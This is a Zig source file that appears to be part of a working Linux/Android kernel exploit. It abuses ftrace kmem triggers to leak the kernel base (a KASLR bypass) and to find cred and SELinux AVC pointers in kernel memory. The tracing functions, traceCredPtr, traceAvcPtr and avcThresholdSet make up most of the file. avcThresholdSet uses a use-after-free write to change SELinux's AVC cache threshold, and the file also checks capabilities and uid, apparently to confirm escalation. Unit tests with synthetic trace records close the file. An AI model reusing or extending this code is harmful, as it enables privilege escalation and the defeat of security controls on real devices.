const std = @import("std");
const sys = @import("sys.zig");
const config = @import("config.zig");
const uaf = @import("uaf.zig");

pub const State = struct {
    tr_pidhit: u32 = 0,
    tr_reqhit: u32 = 0,
    tr_sitehit: u32 = 0,
    tr_ptrs: [8]u64 = @splat(0),
    tr_npts: usize = 0,
    pair_cred: [8]u64 = @splat(0),
    pair_blob: [8]u64 = @splat(0),
    npairs: usize = 0,
    avc_records: u32 = 0,
    avc_pid_recs: u32 = 0,
    avc_page_commit: u64 = 0,
    avc_last_ptr: u64 = 0,
    avc_vendor_block: bool = false,
    avc_ptrs: [config.AVC_MAX_CAND]u64 = @splat(0),
    avc_sites: [config.AVC_MAX_CAND]u64 = @splat(0),
    avc_npts: usize = 0,
    avc_site_hit: bool = false,
};

pub var state: State = .{};

fn trU32(b: []const u8, o: usize) u32 {
    return std.mem.readInt(u32, b[o..][0..4], .little);
}

fn trU64(b: []const u8, o: usize) u64 {
    return std.mem.readInt(u64, b[o..][0..8], .little);
}

fn traceWr(path: [*:0]const u8, s: []const u8) bool {
    return sys.writeTextFile(path, s);
}

fn traceDrainCpu(cpu: u32) void {
    var path_buf: [128]u8 = undefined;
    const path = std.mem.printSentinel(&path_buf, config.TR_PATH ++ "/per_cpu/cpu{d}/trace_pipe_raw", .{cpu}, 0) catch return;
    const fd = sys.c.open(path, sys.O_RDONLY | sys.O_NONBLOCK | sys.O_CLOEXEC, 0);
    if (fd < 0) return;
    defer _ = sys.c.close(fd);
    var tmp: [65536]u8 = undefined;
    var total: usize = 0;
    while (total < (16 << 20)) {
        const n = sys.c.read(fd, &tmp, tmp.len);
        if (n <= 0) break;
        total += @intCast(n);
    }
}

pub fn traceReset() void {
    const fd = sys.c.open(config.TR_PATH ++ "/trace", sys.O_WRONLY | sys.O_TRUNC | sys.O_CLOEXEC, 0);
    if (fd >= 0) _ = sys.c.close(fd);
    var c: u32 = 0;
    while (c < 8) : (c += 1) traceDrainCpu(c);
}

fn traceKick() void {
    const n: usize = 4 << 20;
    const p = std.heap.page_allocator.alloc(u8, n) catch return;
    defer std.heap.page_allocator.free(p);
    var i: usize = 0;
    while (i < n) : (i += 4096) p[i] = 1;
}

pub fn tracePrepare() bool {
    _ = traceWr(config.TR_PATH ++ "/tracing_on", "0");
    traceReset();
    _ = traceWr(config.TR_PATH ++ "/events/kmem/rss_stat/trigger", "!enable_event:kmem:kmem_cache_alloc\n");
    _ = traceWr(config.TR_PATH ++ "/events/kmem/rss_stat/trigger", "!enable_event:kmem:kmalloc\n");
    if (!traceWr(config.TR_PATH ++ "/events/kmem/rss_stat/trigger", "enable_event:kmem:kmem_cache_alloc\n")) return false;
    _ = traceWr(config.TR_PATH ++ "/events/kmem/rss_stat/trigger", "enable_event:kmem:kmalloc\n");
    _ = traceWr(config.TR_PATH ++ "/tracing_on", "0");
    traceReset();
    traceKick();
    sys.sleepMs(30);
    _ = traceWr(config.TR_PATH ++ "/tracing_on", "0");
    traceReset();
    return true;
}

pub fn traceReadCpu(cpu: u32, buf: []u8) isize {
    var path_buf: [128]u8 = undefined;
    const path = std.mem.printSentinel(&path_buf, config.TR_PATH ++ "/per_cpu/cpu{d}/trace_pipe_raw", .{cpu}, 0) catch return -1;
    const fd = sys.c.open(path, sys.O_RDONLY | sys.O_NONBLOCK | sys.O_CLOEXEC, 0);
    if (fd < 0) return -1;
    defer _ = sys.c.close(fd);
    var total: usize = 0;
    while (total < buf.len) {
        const n = sys.c.read(fd, buf.ptr + total, buf.len - total);
        if (n <= 0) break;
        total += @intCast(n);
    }
    return @intCast(total);
}

fn traceParseHeader(b: []const u8, o: usize, end: usize) struct { total: usize, data: bool, p: usize, ok: bool } {
    const hdr = trU32(b, o);
    const tl = hdr & 31;
    const td = hdr >> 5;
    var total: usize = 0;
    var data = false;
    if (tl == 29) {
        if (td == 0) return .{ .total = 0, .data = false, .p = 0, .ok = false };
        if (o + 8 > end) return .{ .total = 0, .data = false, .p = 0, .ok = false };
        total = 4 + @as(usize, trU32(b, o + 4));
    } else if (tl == 30 or tl == 31) {
        total = 8;
    } else if (tl == 0) {
        if (o + 8 > end) return .{ .total = 0, .data = false, .p = 0, .ok = false };
        total = 4 + @as(usize, trU32(b, o + 4));
        data = true;
    } else {
        total = 4 + @as(usize, tl) * 4;
        data = true;
    }
    const p = o + @as(usize, if (tl == 0) 8 else 4);
    return .{ .total = total, .data = data, .p = p, .ok = true };
}

fn traceReqOffset(profile: *const config.Profile, elen: usize) usize {
    return if (profile.trace_layout == 618 and elen >= 61) 32 else 24;
}

pub fn traceLeakSite(raw: []const u8, pid: i32, profile: *const config.Profile) ?u64 {
    if (profile.trace.link == 0 or profile.trace.req == 0 or profile.trace.site_low21 == 0) return null;

    var base: usize = 0;
    while (base + 4096 <= raw.len) : (base += 4096) {
        const commit = trU64(raw, base + 8);
        const capped: usize = @intCast(@min(commit, @as(u64, 4096)));
        var end = base + 16 + capped;
        if (end > base + 4096) end = base + 4096;
        var o = base + 16;
        while (o + 4 <= end) {
            const h = traceParseHeader(raw, o, end);
            if (!h.ok) break;
            const total = h.total;
            const p = h.p;
            if (h.data and total >= 28 and p + 41 <= end and @as(i32, @bitCast(trU32(raw, p + 4))) == pid) {
                const elen = total - (p - o);
                const site = trU64(raw, p + 8);
                const req = trU64(raw, p + traceReqOffset(profile, elen));
                if ((site & 0x1fffff) == profile.trace.site_low21 and req == profile.trace.req) {
                    return site;
                }
            }
            if (total < 4) break;
            if (o + total <= o) break;
            o += total;
        }
    }
    return null;
}

pub fn leakSlide(profile: *const config.Profile, cpu: u32, slide_out: *u64) bool {
    if (profile.trace.link == 0 or profile.trace.req == 0 or profile.trace.site_low21 == 0) {
        sys.log("[-] trace leak: disabled in profile\n", .{});
        return false;
    }
    if (!tracePrepare()) {
        sys.log("[-] trace leak: trace prepare failed\n", .{});
        return false;
    }

    const raw = sys.allocator.alloc(u8, config.TRACE_BUF_BYTES) catch {
        sys.log("[-] trace leak: buffer alloc failed\n", .{});
        return false;
    };
    defer sys.allocator.free(raw);

    const pid = sys.c.getpid();
    const attempts = if (profile.trace.attempts == 0) 1 else profile.trace.attempts;
    var attempt: usize = 0;
    while (attempt < attempts) : (attempt += 1) {
        traceReset();
        _ = traceWr(config.TR_PATH ++ "/tracing_on", "1");
        const timer_err = sys.timerKick();
        if (timer_err != 0) {
            _ = traceWr(config.TR_PATH ++ "/tracing_on", "0");
            sys.log("[-] trace leak: timer_create failed errno={d}\n", .{timer_err});
            sys.sleepMs(20);
            continue;
        }
        _ = traceWr(config.TR_PATH ++ "/tracing_on", "0");

        const n = traceReadCpu(cpu, raw);
        if (n > 0) {
            if (traceLeakSite(raw[0..@intCast(n)], pid, profile)) |site| {
                const slide = site -% profile.trace.link;
                if ((slide >> 38) == 0) {
                    sys.log("[+] trace-site slide = 0x{x} site=0x{x} (attempt {d})\n", .{ slide, site, attempt + 1 });
                    slide_out.* = slide;
                    return true;
                }
                sys.log("[k] trace leak: bad slide=0x{x} site=0x{x}\n", .{ slide, site });
            }
        }
        sys.sleepMs(50);
    }
    sys.log("[-] trace leak failed after {d} attempts\n", .{attempts});
    return false;
}

pub fn traceCredPtr(raw: []const u8, pid: i32, profile: *const config.Profile) u64 {
    var last: u64 = 0;
    var pending: u64 = 0;
    state.tr_pidhit = 0;
    state.tr_reqhit = 0;
    state.tr_sitehit = 0;
    state.tr_npts = 0;
    state.npairs = 0;

    var base: usize = 0;
    while (base + 4096 <= raw.len) : (base += 4096) {
        const commit = trU64(raw, base + 8);
        const capped: usize = @intCast(@min(commit, @as(u64, 4096)));
        var end = base + 16 + capped;
        if (end > base + 4096) end = base + 4096;
        var o = base + 16;
        while (o + 4 <= end) {
            const h = traceParseHeader(raw, o, end);
            if (!h.ok) break;
            const total = h.total;
            const p = h.p;
            if (h.data and total >= 28 and p + 41 <= end and @as(i32, @bitCast(trU32(raw, p + 4))) == pid) {
                const elen = total - (p - o);
                const site = trU64(raw, p + 8);
                const ptr = trU64(raw, p + 16);
                const req_off: usize = if (profile.trace_layout == 618 and elen >= 61) 32 else 24;
                const req = trU64(raw, p + req_off);
                state.tr_pidhit += 1;
                if (req == profile.cred_req) state.tr_reqhit += 1;
                if ((site & 0x1fffff) == profile.cred_site_low21 or profile.cred_site_low21 == 0) {
                    state.tr_sitehit += 1;
                }
                if (req == profile.cred_req and
                    ((site & 0x1fffff) == profile.cred_site_low21 or profile.cred_site_low21 == 0))
                {
                    last = ptr;
                    pending = ptr;
                    var dup = false;
                    var k: usize = 0;
                    while (k < state.tr_npts) : (k += 1) {
                        if (state.tr_ptrs[k] == ptr) dup = true;
                    }
                    if (!dup and state.tr_npts < state.tr_ptrs.len) {
                        state.tr_ptrs[state.tr_npts] = ptr;
                        state.tr_npts += 1;
                    }
                } else if (pending != 0 and req >= profile.blob_req_min and req <= profile.blob_req_max and
                    ((site & 0x1fffff) == profile.blob_site_low21 or profile.blob_site_low21 == 0))
                {
                    if (state.npairs < state.pair_cred.len) {
                        state.pair_cred[state.npairs] = pending;
                        state.pair_blob[state.npairs] = ptr;
                        state.npairs += 1;
                    }
                    pending = 0;
                }
            }
            if (total < 4) break;
            if (o + total <= o) break;
            o += total;
        }
    }
    return last;
}

pub fn traceAvcPtr(raw: []const u8, pid: i32, profile: *const config.Profile) u64 {
    var last: u64 = 0;
    var all_ptrs: [config.AVC_MAX_CAND]u64 = @splat(0);
    var all_sites: [config.AVC_MAX_CAND]u64 = @splat(0);
    var nall: usize = 0;
    state.avc_records = 0;
    state.avc_pid_recs = 0;
    state.avc_page_commit = 0;
    state.avc_npts = 0;
    state.avc_site_hit = false;

    var base: usize = 0;
    while (base + 4096 <= raw.len) : (base += 4096) {
        const commit = trU64(raw, base + 8);
        if (commit > state.avc_page_commit) state.avc_page_commit = commit;
        const capped: usize = @intCast(@min(commit, @as(u64, 4096)));
        var end = base + 16 + capped;
        if (end > base + 4096) end = base + 4096;
        var o = base + 16;
        while (o + 4 <= end) {
            const h = traceParseHeader(raw, o, end);
            if (!h.ok) break;
            const total = h.total;
            const p = h.p;
            if (h.data and total >= 28 and p + 41 <= end and @as(i32, @bitCast(trU32(raw, p + 4))) == pid) {
                state.avc_pid_recs += 1;
                const site = trU64(raw, p + 8);
                const ptr = trU64(raw, p + 16);
                const elen = total - (p - o);
                const req_off: usize = if (profile.trace_layout == 618 and elen >= 61) 32 else 24;
                const req = trU64(raw, p + req_off);
                if (req == profile.avc_req) {
                    state.avc_records += 1;
                    if (nall < all_ptrs.len) {
                        all_ptrs[nall] = ptr;
                        all_sites[nall] = site;
                        nall += 1;
                    }
                    if ((site & 0x1fffff) == profile.avc_site_low21 or profile.avc_site_low21 == 0) {
                        var dup = false;
                        var k: usize = 0;
                        while (k < state.avc_npts) : (k += 1) {
                            if (state.avc_ptrs[k] == ptr) {
                                dup = true;
                                break;
                            }
                        }
                        if (!dup and state.avc_npts < state.avc_ptrs.len) {
                            state.avc_ptrs[state.avc_npts] = ptr;
                            state.avc_sites[state.avc_npts] = site;
                            state.avc_npts += 1;
                        }
                        state.avc_site_hit = true;
                        state.avc_last_ptr = ptr;
                        last = ptr;
                    }
                }
            }
            if (total < 4) break;
            if (o + total <= o) break;
            o += total;
        }
    }
    if (state.avc_npts == 0 and profile.avc_site_low21 != 0) return last;
    if (state.avc_npts == 0) {
        var k: usize = 0;
        var m: usize = 0;
        while (k < nall and m < state.avc_ptrs.len) : (k += 1) {
            var dup = false;
            var j: usize = 0;
            while (j < m) : (j += 1) {
                if (state.avc_ptrs[j] == all_ptrs[k]) {
                    dup = true;
                    break;
                }
            }
            if (!dup) {
                state.avc_ptrs[m] = all_ptrs[k];
                state.avc_sites[m] = all_sites[k];
                m += 1;
            }
        }
        state.avc_npts = m;
    }
    return last;
}

pub fn selinuxEnforceNow() i32 {
    var b: [8]u8 = undefined;
    const n = sys.readFileInto("/sys/fs/selinux/enforce", &b) orelse return -1;
    const s = std.mem.trim(u8, b[0..n], " \t\r\n");
    const v = std.fmt.parseInt(i32, s, 10) catch return -1;
    return v;
}

fn parseUint(s: []const u8) ?u64 {
    const t = std.mem.trim(u8, s, " \t\r\n");
    if (t.len == 0) return null;
    var end: usize = 0;
    while (end < t.len and t[end] >= '0' and t[end] <= '9') : (end += 1) {}
    if (end == 0) return null;
    return std.fmt.parseInt(u64, t[0..end], 10) catch null;
}

fn parseHexAfter(s: []const u8, key: []const u8) ?u64 {
    const idx = std.mem.indexOf(u8, s, key) orelse return null;
    var p = idx + key.len;
    while (p < s.len and (s[p] == ' ' or s[p] == '\t')) : (p += 1) {}
    var end = p;
    while (end < s.len and std.ascii.isHex(s[end])) : (end += 1) {}
    if (end == p) return null;
    return std.fmt.parseInt(u64, s[p..end], 16) catch null;
}

pub fn childFsuid() u32 {
    var sb: [2048]u8 = undefined;
    const n = sys.readFileInto("/proc/self/status", &sb) orelse return 0xffffffff;
    const s = sb[0..n];
    const idx = std.mem.indexOf(u8, s, "\nUid:") orelse return 0xffffffff;
    const line_end = std.mem.indexOfScalarPos(u8, s, idx + 1, '\n') orelse s.len;
    var it = std.mem.tokenizeAny(u8, s[idx + 1 .. line_end], " \t");
    _ = it.next();
    var k: usize = 0;
    while (k < 3) : (k += 1) _ = it.next();
    const val = it.next() orelse return 0xffffffff;
    return std.fmt.parseInt(u32, val, 10) catch 0xffffffff;
}

pub fn childAvcEntries() u32 {
    var b: [256]u8 = undefined;
    const n = sys.readFileInto("/sys/fs/selinux/avc/hash_stats", &b) orelse return 0xffffffff;
    const s = b[0..n];
    const idx = std.mem.indexOf(u8, s, "entries:") orelse return 0xffffffff;
    const v = parseUint(s[idx + 8 ..]) orelse return 0xffffffff;
    return @intCast(v);
}

pub fn avcThresholdNow() i32 {
    var b: [64]u8 = undefined;
    const n = sys.readFileInto("/sys/fs/selinux/avc/cache_threshold", &b) orelse return -1;
    const s = std.mem.trim(u8, b[0..n], " \t\r\n");
    return std.fmt.parseInt(i32, s, 10) catch -1;
}

pub fn avcEntriesNow() i32 {
    var b: [256]u8 = undefined;
    const n = sys.readFileInto("/sys/fs/selinux/avc/hash_stats", &b) orelse return -1;
    const s = b[0..n];
    const idx = std.mem.indexOf(u8, s, "entries:") orelse return -1;
    const v = parseUint(s[idx + 8 ..]) orelse return -1;
    return @intCast(v);
}

pub fn readCaps(out: *[2]u64) void {
    out[0] = 0;
    out[1] = 0;
    var sb: [4096]u8 = undefined;
    const n = sys.readFileInto("/proc/self/status", &sb) orelse return;
    const s = sb[0..n];
    if (parseHexAfter(s, "CapEff:")) |v| out[0] = v;
    if (parseHexAfter(s, "CapBnd:")) |v| out[1] = v;
}

pub fn avcThresholdSet(profile: *const config.Profile, uaf_addr: u64, v: u32, spray_n: usize, spread_ms: i64) bool {
    if (uaf_addr == 0) return false;
    var t: usize = 0;
    while (t < 6) : (t += 1) {
        if (v != 0) {
            _ = uaf.directUafWrite(profile, uaf_addr, spray_n, spread_ms);
        } else {
            _ = uaf.directUafWriteSyn(profile, uaf_addr, spray_n, spread_ms);
        }
        uaf.sprayDrain();
        const now = avcThresholdNow();
        if (now >= 0 and (if (v != 0) now >= 0x1000 else now == 0)) return true;
    }
    return false;
}

pub fn avcEvictAndRestore(profile: *const config.Profile, uaf_addr: u64, restore: u32, spray_n: usize, spread_ms: i64) bool {
    if (!avcThresholdSet(profile, uaf_addr, 0, spray_n, spread_ms)) return false;
    var waited: i64 = 0;
    while (waited < 5000) {
        sys.sleepMs(200);
        waited += 200;
        const entries = avcEntriesNow();
        if (entries >= 0 and entries <= 48) {
            sys.log("[*] avc: evicted after {d}ms entries={d}\n", .{ waited, entries });
            break;
        }
    }
    if (waited >= 5000) sys.log("[*] avc: evict timeout entries={d}\n", .{avcEntriesNow()});
    return avcThresholdSet(profile, uaf_addr, restore, spray_n, spread_ms);
}

fn testProfile() config.Profile {
    var p = config.Profile{};
    p.trace.link = 0xffffffc0083c0f80;
    p.trace.req = 0x108;
    p.trace.site_low21 = 0x1c0f80;
    p.trace.attempts = 6;
    p.cred_req = 176;
    p.blob_req_min = 8;
    p.blob_req_max = 128;
    p.avc_req = 72;
    p.avc_site_low21 = 0xecc60;
    return p;
}

test "trace cred pair parse" {
    const testing = std.testing;
    var page: [4096]u8 = @splat(0);
    var p = testProfile();
    const pid: u32 = 1234;
    const sites = [_]u64{ 0xffffffc00808de68, 0xffffffc00806f000 };
    const ptrs = [_]u64{ 0xffff800012345678, 0xffff800087654321 };
    const reqs = [_]u64{ p.cred_req, 24 };
    var off: usize = 16;
    for (0..2) |k| {
        const total: u32 = 56;
        std.mem.writeInt(u32, page[off..][0..4], 0, .little);
        std.mem.writeInt(u32, page[off + 4 ..][0..4], total - 4, .little);
        const d = off + 8;
        std.mem.writeInt(u32, page[d + 4 ..][0..4], pid, .little);
        std.mem.writeInt(u64, page[d + 8 ..][0..8], sites[k], .little);
        std.mem.writeInt(u64, page[d + 16 ..][0..8], ptrs[k], .little);
        std.mem.writeInt(u64, page[d + 24 ..][0..8], reqs[k], .little);
        off += total;
    }
    std.mem.writeInt(u64, page[8..][0..8], off - 16, .little);
    _ = traceCredPtr(&page, @bitCast(pid), &p);
    try testing.expectEqual(@as(usize, 1), state.npairs);
    try testing.expectEqual(ptrs[0], state.pair_cred[0]);
    try testing.expectEqual(ptrs[1], state.pair_blob[0]);
    try testing.expectEqual(@as(usize, 1), state.tr_npts);
    try testing.expectEqual(ptrs[0], state.tr_ptrs[0]);

    _ = traceCredPtr(&page, 999, &p);
    try testing.expectEqual(@as(usize, 0), state.npairs);
}

test "trace avc parse" {
    const testing = std.testing;
    var page: [4096]u8 = @splat(0);
    var p = testProfile();
    const pid: u32 = 4321;
    const ptr: u64 = 0xffff8000deadbeef;
    const site: u64 = 0xffffffc000000000 | p.avc_site_low21;
    const off: usize = 16;
    const total: u32 = 56;
    std.mem.writeInt(u32, page[off..][0..4], 0, .little);
    std.mem.writeInt(u32, page[off + 4 ..][0..4], total - 4, .little);
    const d = off + 8;
    std.mem.writeInt(u32, page[d + 4 ..][0..4], pid, .little);
    std.mem.writeInt(u64, page[d + 8 ..][0..8], site, .little);
    std.mem.writeInt(u64, page[d + 16 ..][0..8], ptr, .little);
    std.mem.writeInt(u64, page[d + 24 ..][0..8], p.avc_req, .little);
    std.mem.writeInt(u64, page[8..][0..8], total, .little);
    _ = traceAvcPtr(&page, @bitCast(pid), &p);
    try testing.expectEqual(@as(usize, 1), state.avc_npts);
    try testing.expectEqual(ptr, state.avc_ptrs[0]);
    try testing.expectEqual(ptr, state.avc_last_ptr);
    try testing.expect(state.avc_site_hit);
}

test "trace leak site parse" {
    const testing = std.testing;
    var page: [4096]u8 = @splat(0);
    var p = testProfile();
    const pid: u32 = 1234;
    const site: u64 = p.trace.link +% 0x400000;
    const off: usize = 16;
    const total: u32 = 56;
    std.mem.writeInt(u32, page[off..][0..4], 0, .little);
    std.mem.writeInt(u32, page[off + 4 ..][0..4], total - 4, .little);
    const d = off + 8;
    std.mem.writeInt(u32, page[d + 4 ..][0..4], pid, .little);
    std.mem.writeInt(u64, page[d + 8 ..][0..8], site, .little);
    std.mem.writeInt(u64, page[d + 24 ..][0..8], p.trace.req, .little);
    std.mem.writeInt(u64, page[8..][0..8], total, .little);
    try testing.expectEqual(@as(?u64, site), traceLeakSite(&page, @bitCast(pid), &p));
    try testing.expectEqual(@as(?u64, null), traceLeakSite(&page, 999, &p));
}
